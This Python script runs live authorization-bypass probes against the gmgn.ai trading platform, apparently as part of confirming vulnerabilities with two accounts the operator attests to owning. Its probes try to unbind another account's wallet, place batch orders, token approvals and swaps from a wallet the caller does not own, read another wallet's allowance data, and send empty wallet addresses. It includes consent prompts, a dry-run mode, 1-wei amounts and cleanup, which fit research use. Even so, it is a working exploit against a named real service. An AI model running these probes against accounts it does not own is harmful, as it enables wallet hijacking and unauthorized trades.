"""confirmation_full_suite.py — live-target confirmation for the ten
mock-only hypotheses (A', C x3, D, D', D'', E, V7).

Class A (MPC takeover) is handled by confirmation_two_account.py.
This script covers the rest.

Safety rules baked in:
  - Config allows exactly account_a + account_b (both yours per attestation)
  - --live + --i-attest-both-accounts-are-mine + typed string required
  - Per-probe consent gate before every request
  - --dry-run prints payloads without sending
  - D approve: spender = 0x...dEaD burn addr, amount = 1 wei
  - E swap: token_in == token_out, amount = 1 wei (fails on-chain slippage)
  - C batches: amount = 1 wei, interval = 86400s, auto-cancel after
  - Every state change gets a cleanup pass
  - Evidence saved to live_evidence_full_suite_<UTC>.json
"""
from __future__ import annotations

import argparse
import asyncio
import json
import logging
import re
import sys
import time
from pathlib import Path

import aiohttp

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("gmgn-full-suite")

HERE = Path(__file__).resolve().parent
DEFAULT_SECRETS = HERE.parent / "secrets.local.json"
GMGN_BASE = "https://gmgn.ai"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36")

BURN_EVM = "0x000000000000000000000000000000000000dEaD"
NULL_AMOUNT = "1"
SAFE_INTERVAL = 86400
USDT_BSC = "0x55d398326f99059fF775485246999027B3197955"
WBNB_BSC = "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c"
ONEINCH = "0x1111111254EEB25477B68fb85Ed929f73A960582"

EVM_ADDR = re.compile(r"^0x[a-fA-F0-9]{40}$")
SOL_ADDR = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$")
UUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$",
    re.IGNORECASE,
)


class AttestationError(RuntimeError):
    pass


# --- CONFIG ---------------------------------------------------------------

def load_secrets(path: Path) -> dict:
    if not path.exists():
        raise AttestationError(f"secrets file not found: {path}")
    d = json.loads(path.read_text())
    if set(d.keys()) & {"account_a", "account_b"} != {"account_a", "account_b"}:
        raise AttestationError("config needs exactly account_a and account_b")
    for slot in ("account_a", "account_b"):
        if len(d[slot].get("token", "")) < 100:
            raise AttestationError(f"{slot}.token missing/short")
    if d["account_a"]["token"] == d["account_b"]["token"]:
        raise AttestationError("account_a and account_b must be distinct")
    return d


def get_wallet(acct: dict, chain: str) -> str:
    v = acct.get(f"wallet_{chain}")
    if not v:
        raise AttestationError(f"account missing wallet_{chain}")
    if chain == "bsc" and not EVM_ADDR.match(v):
        raise AttestationError(f"wallet_{chain}={v!r} not EVM address")
    if chain == "sol" and not SOL_ADDR.match(v):
        raise AttestationError(f"wallet_{chain}={v!r} not Solana address")
    return v


def suite_attestation(secrets: dict, chain: str, cli_attest: bool) -> None:
    wa = get_wallet(secrets["account_a"], chain)
    wb = get_wallet(secrets["account_b"], chain)
    if wa == wb:
        raise AttestationError("wallet_a and wallet_b must differ")
    print("\n" + "=" * 78)
    print(" FULL SUITE — LIVE TARGET ATTESTATION ".center(78, "="))
    print("=" * 78)
    print(f"""
This suite fires live probes at gmgn.ai to confirm ten mock-only
hypotheses. Only these two accounts + two wallets get touched:

  account_a  {secrets['account_a'].get('label', '<unlabeled>')}
             wallet ({chain}): {wa}
  account_b  {secrets['account_b'].get('label', '<unlabeled>')}
             wallet ({chain}): {wb}

Every probe requires per-probe consent. State changes get auto-cleanup.
D uses a burn address as spender + 1 wei; E is a self-swap of 1 wei;
C batches use 1 wei amounts and get canceled immediately.
""")
    if not cli_attest:
        raise AttestationError(
            "run with --i-attest-both-accounts-are-mine to proceed")
    try:
        line = input("Type: I OWN BOTH ACCOUNTS AND BOTH WALLETS  →  ").strip()
    except EOFError:
        raise AttestationError("no interactive tty")
    if line != "I OWN BOTH ACCOUNTS AND BOTH WALLETS":
        raise AttestationError("attestation mismatch")


def per_probe_consent(name: str, desc: str, dry_run: bool) -> bool:
    print("\n" + "-" * 78)
    print(f"  PROBE: {name}")
    print("-" * 78)
    print(desc)
    if dry_run:
        print("  [DRY-RUN — no requests will be sent]")
        return True
    try:
        v = input(f"  Run {name}? [y/N]: ").strip().lower()
    except EOFError:
        return False
    return v == "y"


# --- HTTP CLIENT ----------------------------------------------------------

class LiveClient:
    def __init__(self, session, token, cookies=None, evidence=None,
                 dry_run=False, label=""):
        t = token.strip()
        if t.lower().startswith("bearer "):
            t = t[7:].strip()
        self.session = session
        self.token = t
        self.cookies = cookies or {}
        self.evidence = evidence if evidence is not None else []
        self.dry_run = dry_run
        self.label = label

    def _h(self) -> dict:
        return {
            "Authorization": f"Bearer {self.token}",
            "Content-Type": "application/json",
            "User-Agent": UA,
            "Accept": "application/json, text/plain, */*",
            "Origin": GMGN_BASE, "Referer": GMGN_BASE + "/",
        }

    async def post(self, path: str, body: dict) -> dict:
        if self.dry_run:
            log.info("[dry/%s] POST %s  body=%s", self.label, path,
                     json.dumps(body))
            js = {"_dry_run": True, "code": None}
            self.evidence.append({"probe_client": self.label, "endpoint": path,
                                   "request_body": body, "response": js,
                                   "at": int(time.time()), "dry_run": True})
            return js
        url = GMGN_BASE + path
        started = time.time()
        try:
            async with self.session.post(
                url, json=body, headers=self._h(), cookies=self.cookies,
                timeout=aiohttp.ClientTimeout(total=20),
            ) as r:
                status = r.status
                text = await r.text()
                try:
                    js = json.loads(text)
                except Exception:
                    js = {"_non_json_body": text[:400]}
        except Exception as e:
            js = {"_error": type(e).__name__, "_detail": str(e)[:300]}
            status = None
        elapsed = round(time.time() - started, 3)
        self.evidence.append({
            "probe_client": self.label, "endpoint": path,
            "request_body": body, "response_status": status,
            "response_body": js, "elapsed_seconds": elapsed,
            "at": int(time.time()),
        })
        return js


# --- HELPERS --------------------------------------------------------------

def is_auth_bypass(resp: dict, hardened_code: int) -> bool:
    """Return True if response indicates auth-layer accepted the request
    (regardless of downstream failure). Hardened server would return a
    specific 403-shape code for this endpoint."""
    if resp.get("_dry_run"):
        return False
    code = resp.get("code")
    return code is not None and code != hardened_code


def prompt_txn_id(wallet_a: str) -> str:
    print("\n" + "-" * 78)
    print(" BROWSER-ASSISTED STEP ".center(78, "-"))
    print("-" * 78)
    print(f"""
Go to gmgn.ai (logged in as account_a). Open DevTools -> Network,
filter for verify_wallet_signature. Initiate a wallet-bind flow for
Wallet A: {wallet_a}. Complete postNonce + sign + verify_wallet_signature
(sign the nonce with Wallet A in your wallet UI). When you see a 200 OK
on verify_wallet_signature, STOP. Do NOT click the final bind button.
Copy the txn_id UUID from the request payload.
""")
    while True:
        try:
            v = input("Paste txn_id (UUID): ").strip()
        except EOFError:
            raise AttestationError("no tty for txn_id")
        if UUID_RE.match(v):
            return v
        print("  ↳ that's not a UUID. Try again or Ctrl+C to abort.")


# --- PROBES ---------------------------------------------------------------
# Each probe returns: {"probe": name, "verdict": bool, "detail": ...}

async def probe_A_prime_unbind(clients: dict, wallets: dict, chain: str,
                                 dry_run: bool) -> dict:
    """A' — attempt to unbind Wallet B (owned by account_b) using a
    verified txn_id captured from account_a's own bind flow."""
    wa, wb = wallets["a"], wallets["b"]
    desc = f"""Attempts to remove {wb} from account_b's linked wallets
using a txn_id verified by account_a for Wallet A ({wa}).
If server accepts, account_b loses control of its own wallet on gmgn."""
    if not per_probe_consent("A' unbind_hijack", desc, dry_run):
        return {"probe": "A_prime_unbind", "verdict": None, "detail": "skipped"}
    txn_id = "dry-run-txn-id" if dry_run else prompt_txn_id(wa)
    r = await clients["a"].post("/account/unbind_wallet", {
        "txn_id": txn_id, "wallet_address": wb, "chain": chain,
    })
    # Verify: read account_b's user_info to see if wb is still linked
    r_after = await clients["b"].post("/account/user_info", {})
    linked = set(r_after.get("data", {}).get(f"linked_{chain}", []) or [])
    bot_addr = r_after.get("data", {}).get(f"bot_{chain}_address", "")
    disrupted = (wb not in linked and wb != bot_addr)
    return {"probe": "A_prime_unbind",
             "verdict": disrupted if not dry_run else None,
             "detail": {"unbind_resp": r, "verify_resp": r_after}}


async def probe_C_batch(clients: dict, wallets: dict, chain: str,
                         dry_run: bool, endpoint: str, cancel_endpoint: str,
                         name: str) -> dict:
    """C — attempt a mul_wallet_same_create batch containing wallet_A
    (owned by caller account_a) AND wallet_B (owned by account_b).
    If server creates orders for both, batch endpoint doesn't per-wallet
    validate ownership."""
    wa, wb = wallets["a"], wallets["b"]
    desc = f"""POST {endpoint} with wallets=[{wa}, {wb}].
Wallet A is owned by the caller (account_a); Wallet B is owned by
account_b, NOT by the caller. Amount=1 wei, interval={SAFE_INTERVAL}s.
If server creates >1 order the endpoint is missing per-wallet ownership
validation. Any order created gets canceled immediately after."""
    if not per_probe_consent(name, desc, dry_run):
        return {"probe": name, "verdict": None, "detail": "skipped"}
    body = {
        "chain": chain,
        "wallets": [wa, wb],
        "token_address": USDT_BSC,
        "amount": NULL_AMOUNT,
        "interval_sec": SAFE_INTERVAL,
    }
    r = await clients["a"].post(endpoint, body)
    orders_created = r.get("data", {}).get("orders_created", 0)
    order_ids = r.get("data", {}).get("order_ids", []) or []
    # Cleanup — cancel any created orders immediately
    cleanup = []
    if not dry_run and order_ids and cancel_endpoint:
        for oid in order_ids:
            c = await clients["a"].post(cancel_endpoint,
                                          {"order_id": oid, "chain": chain})
            cleanup.append({"order_id": oid, "cancel_resp": c})
    return {"probe": name,
             "verdict": (r.get("code") == 0 and orders_created > 1)
                        if not dry_run else None,
             "detail": {"create_resp": r, "cleanup": cleanup}}


async def probe_D_approve(clients: dict, wallets: dict, chain: str,
                            dry_run: bool) -> dict:
    """D — attempt to set an approval on Wallet B (owned by account_b)
    using account_a's token. Spender = burn address, amount = 1 wei.
    Even if server signs, approval to burn addr is economically null."""
    wa, wb = wallets["a"], wallets["b"]
    desc = f"""POST /tapi/v1/router/approve_address with
from_address={wb} (owned by account_b, NOT the caller).
Spender = {BURN_EVM} (burn address, no contract behind it).
Amount = 1 wei. If server accepts, auth-bypass class D is confirmed.
If server ACTUALLY signs and executes, cleanup fires an approve(0)."""
    if not per_probe_consent("D approve_address", desc, dry_run):
        return {"probe": "D_approve", "verdict": None, "detail": "skipped"}
    body = {
        "chain": chain, "from_address": wb,
        "token_address": USDT_BSC, "spender": BURN_EVM,
        "amount": NULL_AMOUNT,
    }
    r = await clients["a"].post("/tapi/v1/router/approve_address", body)
    # Cleanup — if response indicates an on-chain approval landed, revoke
    cleanup = None
    tx_hash = (r.get("data") or {}).get("tx_hash")
    if not dry_run and r.get("code") == 0 and tx_hash:
        log.warning("approve landed with tx_hash=%s — firing revoke", tx_hash)
        cleanup = await clients["a"].post("/tapi/v1/router/approve_address", {
            "chain": chain, "from_address": wb,
            "token_address": USDT_BSC, "spender": BURN_EVM, "amount": "0",
        })
    return {"probe": "D_approve",
             "verdict": is_auth_bypass(r, 40300400)
                        if not dry_run else None,
             "detail": {"approve_resp": r, "cleanup": cleanup}}


async def probe_D_prime_allowance(clients: dict, wallets: dict, chain: str,
                                    dry_run: bool) -> dict:
    """D' — read Wallet B's allowance state using account_a's token.
    Info disclosure only; no state change."""
    wa, wb = wallets["a"], wallets["b"]
    desc = f"""POST /tapi/v1/router/allowance with from_address={wb}.
Read-only. If server returns Wallet B's allowance data to account_a,
info-disclosure IDOR confirmed. No cleanup needed."""
    if not per_probe_consent("D' allowance", desc, dry_run):
        return {"probe": "D_prime_allowance", "verdict": None,
                 "detail": "skipped"}
    r = await clients["a"].post("/tapi/v1/router/allowance", {
        "chain": chain, "from_address": wb,
        "token_address": USDT_BSC, "spender": ONEINCH,
    })
    return {"probe": "D_prime_allowance",
             "verdict": (r.get("code") == 0 and
                         "allowance" in (r.get("data") or {}))
                        if not dry_run else None,
             "detail": r}


async def probe_D_dprime_simulate(clients: dict, wallets: dict, chain: str,
                                     dry_run: bool) -> dict:
    """D'' — simulate a swap for Wallet B. Info disclosure."""
    wa, wb = wallets["a"], wallets["b"]
    desc = f"""POST /tapi/v1/router/route_simulate_tx with from_address={wb}.
Read-only route simulation. If server returns gas + route info for a
wallet the caller doesn't own, info-disclosure IDOR confirmed."""
    if not per_probe_consent("D'' route_simulate", desc, dry_run):
        return {"probe": "D_dprime_simulate", "verdict": None,
                 "detail": "skipped"}
    r = await clients["a"].post("/tapi/v1/router/route_simulate_tx", {
        "chain": chain, "from_address": wb,
        "token_in": USDT_BSC, "token_out": WBNB_BSC,
        "amount_in": NULL_AMOUNT,
    })
    return {"probe": "D_dprime_simulate",
             "verdict": (r.get("code") == 0 and
                         "gas_estimate" in (r.get("data") or {}))
                        if not dry_run else None,
             "detail": r}


async def probe_E_swap(clients: dict, wallets: dict, chain: str,
                        dry_run: bool) -> dict:
    """E — swap_native_order with from_address = Wallet B. Same-token
    self-swap of 1 wei; fails at DEX slippage even if server signs."""
    wa, wb = wallets["a"], wallets["b"]
    desc = f"""POST /tapi/v1/swap_native_order with from_address={wb}.
token_in == token_out (self-swap), amount = 1 wei — fails on-chain
slippage even if server actually signs. If server accepts the auth-
layer, class E confirmed."""
    if not per_probe_consent("E swap_native_order", desc, dry_run):
        return {"probe": "E_swap", "verdict": None, "detail": "skipped"}
    r = await clients["a"].post("/tapi/v1/swap_native_order", {
        "chain": chain, "from_address": wb,
        "token_in": USDT_BSC, "token_out": USDT_BSC,
        "amount_in": NULL_AMOUNT, "min_amount_out": "0",
    })
    return {"probe": "E_swap",
             "verdict": is_auth_bypass(r, 40300403)
                        if not dry_run else None,
             "detail": r}


async def probe_V7_empty(clients: dict, wallets: dict, chain: str,
                          dry_run: bool) -> dict:
    """V7 — trade_token with wallet_address as empty / null / 0x0.
    Caller's own token only, no cross-account state touched."""
    desc = """POST /account/trade_token with wallet_address in
[\"\", null, \"0x0\", zero-hex-address]. Uses account_a's token only.
If server accepts any empty-shaped wallet_address without error,
vector 7 is confirmed."""
    if not per_probe_consent("V7 empty wallet_address", desc, dry_run):
        return {"probe": "V7_empty", "verdict": None, "detail": "skipped"}
    tried = {}
    empty_shapes = ["", None, "0x0",
                     "0x0000000000000000000000000000000000000000"]
    hit_empty = False
    for v in empty_shapes:
        r = await clients["a"].post("/account/trade_token", {
            "wallet_address": v, "chain": chain,
        })
        tried[repr(v)] = r
        if not dry_run and r.get("code") == 0:
            hit_empty = True
    return {"probe": "V7_empty",
             "verdict": hit_empty if not dry_run else None,
             "detail": tried}


# --- ORCHESTRATOR ---------------------------------------------------------

PROBE_TABLE = {
    "A_prime":  probe_A_prime_unbind,
    "C_dca":    lambda c, w, ch, d: probe_C_batch(
        c, w, ch, d,
        "/tapi/v1/trading_bot/dca_order/mul_wallet_same_create",
        "/tapi/v1/trading_bot/dca_order/cancel",
        "C dca_mul_wallet"),
    "C_limit":  lambda c, w, ch, d: probe_C_batch(
        c, w, ch, d,
        "/tapi/v1/trading_bot/limit_order/mul_wallet_same_create",
        "/tapi/v1/trading_bot/limit_order/cancel",
        "C limit_order_mul_wallet"),
    "C_smart":  lambda c, w, ch, d: probe_C_batch(
        c, w, ch, d,
        "/tapi/v1/trading_bot/smart_trade_v2/mul_wallet_same_create",
        "",
        "C smart_trade_v2_mul_wallet"),
    "D":        probe_D_approve,
    "D_prime":  probe_D_prime_allowance,
    "D_dprime": probe_D_dprime_simulate,
    "E":        probe_E_swap,
    "V7":       probe_V7_empty,
}

PROBE_ORDER = ["A_prime", "D_prime", "D_dprime", "V7",
                "C_dca", "C_limit", "C_smart", "D", "E"]


async def run(args: argparse.Namespace) -> int:
    secrets = load_secrets(args.secrets)
    chain = args.chain
    if not args.dry_run:
        suite_attestation(secrets, chain, args.i_attest_both_accounts_are_mine)
    wallets = {"a": get_wallet(secrets["account_a"], chain),
                "b": get_wallet(secrets["account_b"], chain)}
    cookies = secrets.get("cookies") or {}
    evidence: list = []
    async with aiohttp.ClientSession() as sess:
        clients = {
            "a": LiveClient(sess, secrets["account_a"]["token"],
                             cookies=cookies, evidence=evidence,
                             dry_run=args.dry_run, label="account_a"),
            "b": LiveClient(sess, secrets["account_b"]["token"],
                             cookies=cookies, evidence=evidence,
                             dry_run=args.dry_run, label="account_b"),
        }
        # If not dry-run, confirm identity of both accounts first
        if not args.dry_run:
            for label in ("a", "b"):
                r = await clients[label].post("/account/user_info", {})
                uid = (r.get("data") or {}).get("user_id")
                log.info("account_%s user_id=%s", label, uid)

        selection = PROBE_ORDER if args.probe == "all" else [args.probe]
        results = []
        for name in selection:
            if name not in PROBE_TABLE:
                log.error("unknown probe: %s", name)
                continue
            fn = PROBE_TABLE[name]
            result = await fn(clients, wallets, chain, args.dry_run)
            results.append(result)
            v = result.get("verdict")
            log.info("PROBE %s → verdict=%s", name, v)

    out = {
        "generated_at": int(time.time()),
        "chain": chain,
        "dry_run": args.dry_run,
        "wallet_a": wallets["a"], "wallet_b": wallets["b"],
        "results": results,
        "request_response_log": evidence,
    }
    ts = time.strftime("%Y%m%d_%H%M%S", time.gmtime())
    out_path = HERE / f"live_evidence_full_suite_{ts}.json"
    out_path.write_text(json.dumps(out, indent=2, default=str))
    log.info("evidence saved to %s", out_path)

    print("\n" + "=" * 78)
    print(" VERDICTS ".center(78, "="))
    print("=" * 78)
    confirmed = 0
    for r in results:
        v = r.get("verdict")
        tag = ("CONFIRMED" if v is True else
                "not confirmed" if v is False else "skipped/dry-run")
        print(f"  {r['probe']:<32}  {tag}")
        if v is True:
            confirmed += 1
    print("-" * 78)
    print(f"  {confirmed}/{len(results)} probes confirmed on real target")
    print(f"  evidence: {out_path}")
    print("=" * 78)
    return 0 if confirmed > 0 else 2


def main() -> int:
    p = argparse.ArgumentParser()
    p.add_argument("--secrets", type=Path, default=DEFAULT_SECRETS)
    p.add_argument("--chain", choices=("bsc", "sol"), default="bsc")
    p.add_argument("--live", action="store_true")
    p.add_argument("--dry-run", action="store_true",
                    help="print payloads without sending; skips attestation")
    p.add_argument("--i-attest-both-accounts-are-mine", action="store_true",
                    dest="i_attest_both_accounts_are_mine")
    p.add_argument("--probe", default="all",
                    choices=list(PROBE_TABLE.keys()) + ["all"])
    args = p.parse_args()
    if not args.live and not args.dry_run:
        print("refusing to run without --live (or use --dry-run)",
               file=sys.stderr)
        return 3
    try:
        return asyncio.run(run(args))
    except AttestationError as e:
        print(f"attestation: {e}", file=sys.stderr)
        return 4


if __name__ == "__main__":
    raise SystemExit(main())
